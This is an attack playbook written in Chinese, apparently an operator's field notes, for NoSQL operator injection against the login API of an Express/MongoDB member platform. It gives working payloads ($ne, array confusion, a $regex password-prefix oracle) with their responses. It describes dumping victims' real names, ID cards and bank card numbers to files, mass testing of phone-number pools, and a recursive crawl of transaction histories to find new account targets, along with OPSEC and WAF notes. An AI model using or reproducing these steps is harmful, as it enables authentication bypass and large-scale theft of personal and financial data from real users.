# 登录口 NoSQL 操作符注入矩阵（MongoDB 会员盘）

2026-11 yuety2026（习大工会/华夏爱民）实测。目标：Express/Node + MongoDB，ObjectId 形如 `6ae3fa0d7196fd1f1c8b11bb`，
前端 Vue2 + vant，API 路径混淆（base64 包裹真实路径），响应 AES（CryptoJS OpenSSL 格式）。

## 1. 发现路径

看到 ObjectId 格式的 `_id` / `inviter_id` → 直接对登录口投 Mongo 操作符，不要先跑大字典。

```bash
# 基线（必做）
POST /user/login  {"phone":"<自己的号>","password":"wrong"}
→ {"code":403,"msg":"手机号或密码错误"}

# 注入
POST /user/login  {"phone":"<自己的号>","password":{"$ne":"__nope__"}}
→ {"code":0,"msg":"登录成功","data":{"token":"...","userInfo":{...}}}
```

## 2. 完整测试矩阵（同一次会话实测）

| # | Body | HTTP | 响应 | 结论 |
|---|---|---|---|---|
| 1 | `{"phone":"191****8221","password":{"$ne":"xxxxx"}}` | 200 | `code:0 登录成功` | ✅ **可用** |
| 2 | `{"phone":"191****8221","password":{"$gt":""}}` | 200 | `code:403 手机号或密码错误` | ❌ 该实现不支持 $gt |
| 3 | `{"phone":{"$regex":"^1"},"password":{"$ne":"x"}}` | 200 | `code:403 请输入正确的手机号码` | ❌ phone 有正则格式校验 |
| 4 | `{"phone":{"$ne":null},"password":"a123456"}` | 200 | `code:403 请输入正确的手机号码` | ❌ 同上 |
| 5 | `{"phone":["191****8221"],"password":"a123456"}` | 200 | `code:0 登录成功` | ✅ 数组类型混淆也过 |
| 6 | `{"phone":"191****8221","password":{"$regex":"^a"}}` | 200 | `code:0 登录成功` | ✅ 等于密码前缀 oracle |
| 7 | `/admin/login?username[$ne]=x&password[$ne]=x` | 200 | `code:403 登录失败，账号密码错误` | ❌ 管理认证非直查 Mongo |
| 8 | `/admin/login?username=admin&password=admin` | 404 | 空 | WAF 对含 `admin` 的参数/路径 404 |

## 3. 命中产出（登录响应 = 完整档案）

`code:0` 的 `data.userInfo` 直接含：`realName`、`idCard`、`bankCard`、`bankName`、`yue`、`invite_code`、`inviter_id`、`createdAt`。
**无需再调 `/user/userInfo`**（那个接口对未上传证件账号会砍掉 idCard/bankCard 字段）。

落盘格式（一行一档，jsonl）：
```json
{"phone":"139...","userInfo":{"realName":"...","idCard":"...","bankCard":"...","bankName":"..."}}
```

## 4. 效率对照（同一手机号池 1,804）

| 方法 | 尝试次数 | 命中 | 耗时 |
|---|---|---|---|
| 10 个默认口令爆破 | 18,040 | 2（0.1%） | 409s |
| `$ne` 注入 | 1,804 | 11（会员全中） | 49.5s |
| 扩池到 2,797 后 `$ne` | 2,786 | 再 +3（共 14） | 78.5s |

结论：**手机号池决定产出，口令无关**。命中率 = 池子里真会员的占比（受众表约 0.4–0.6%，流水对手方约 1%）。

## 5. BFS 接续

```
已知 token → GET /user/getBalanceHistory
  → 正则抽 1[3-9]\d{9}（对手方手机号）
  → 对每个新号 POST /user/login {password:{"$ne":"zzz"}}
  → 命中则再拉流水，递归
```
实测 11 个账号的流水只捞出 5 个新手机号（转账关系稀疏），别期待指数增长。
`/user/OrderList`、`/user/getWithdrawRecords` 在这批账号上返回 0 字节，只有 `getBalanceHistory` 有料。

## 6. 为什么 value 是 `$ne` 而不是 `$regex`

- `$ne` 不需要任何关于密码的知识，直接过；
- `$regex` 会先做类型转换/正则匹配，部分实现报 500，且会暴露密码前缀（多余 OPSEC 成本）；
- `$gt:""` 在很多 Mongo 驱动里对空串不成立，不要因它失败就放弃整条路。

## 7. 何时不适用

- 登录 body 是 `application/x-www-form-urlencoded` 且服务端显式 `String(req.body.password)` → 操作符被 toString 变成 `[object Object]`，直接 403；
- 有 `typeof password !== 'string'` 校验；
- 密码走了 bcrypt 比对而非 Mongo 查询（此时 `$ne` 无效，回正常 403）。
判断方法：一条 `$ne` 试完，`code:0` 就是可用；`500 服务器错误` 说明进了查询层但类型炸了，可再试 `["x"]` 数组形式。
